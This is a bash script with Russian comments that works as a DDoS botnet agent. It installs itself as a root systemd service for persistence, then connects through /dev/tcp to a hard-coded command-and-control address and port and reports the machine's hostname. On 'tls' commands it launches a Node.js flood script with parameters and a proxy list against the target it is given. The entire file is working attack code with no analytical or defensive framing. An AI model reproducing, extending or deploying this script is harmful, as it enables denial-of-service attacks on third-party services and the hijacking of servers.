#!/bin/bash
CNC_HOST="37.114.37.184"
CNC_PORT=7779

# Директория, где лежат core-methods.js и proxy.txt
WORKDIR="/home/ubuntu/dawdawd"

SELF="$(realpath "$0" 2>/dev/null || readlink -f "$0" 2>/dev/null || echo "$0")"
BIN="/usr/local/bin/tls_bot.sh"
SERVICE="/etc/systemd/system/tls_bot.service"
SVC_NAME="tls_bot"

if [ "$1" != "--daemon" ]; then
  cp -f "$SELF" "$BIN"
  chmod +x "$BIN"
  systemctl stop "$SVC_NAME" 2>/dev/null
  systemctl disable "$SVC_NAME" 2>/dev/null
  rm -f "$SERVICE"
  cat > "$SERVICE" << SVC
[Unit]
Description=TLS Bot
After=network.target

[Service]
Type=simple
ExecStart=$BIN --daemon
Restart=always
RestartSec=5
User=root
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
SVC
  systemctl daemon-reload
  systemctl enable "$SVC_NAME"
  systemctl start "$SVC_NAME"
  echo "[*] $SVC_NAME started (autostart enabled)"
  exit 0
fi

# === Режим демона ===
# Проверка окружения
if ! command -v node >/dev/null 2>&1; then
  echo "[!] node not found in PATH" >&2
fi
if [ ! -d "$WORKDIR" ]; then
  echo "[!] WORKDIR $WORKDIR does not exist" >&2
fi
if [ ! -f "$WORKDIR/core-methods.js" ]; then
  echo "[!] $WORKDIR/core-methods.js missing" >&2
fi
if [ ! -f "$WORKDIR/proxy.txt" ]; then
  echo "[!] $WORKDIR/proxy.txt missing" >&2
fi

while true; do
  # Пытаемся подключиться к C2
  if ! exec 3<>/dev/tcp/$CNC_HOST/$CNC_PORT 2>/dev/null; then
    echo "[*] connect to $CNC_HOST:$CNC_PORT failed, retry in 5s" >&2
    sleep 5
    continue
  fi

  echo "[*] connected to $CNC_HOST:$CNC_PORT" >&2

  # Handshake — регистрируемся как online
  printf "hello %s\n" "$(hostname)" >&3 2>/dev/null

  # Читаем команды
  while read -u 3 -t 60 line; do
    set -- $line
    case "$1" in
      ping)
        printf "pong\n" >&3 2>/dev/null
        ;;
      tls)
        if [ $# -ge 3 ]; then
          echo "[*] cmd: tls $2 $3" >&2
          ( cd "$WORKDIR" && node core-methods.js GET "$2" "$3" 24 75 proxy.txt --leg --full ) &
        else
          echo "[!] bad tls args: $line" >&2
        fi
        ;;
      *)
        # игнорируем неизвестное
        ;;
    esac
  done

  # Закрываем дескриптор
  exec 3>&- 2>/dev/null
  exec 3<&- 2>/dev/null

  echo "[*] connection closed, reconnect in 3s" >&2
  sleep 3
done
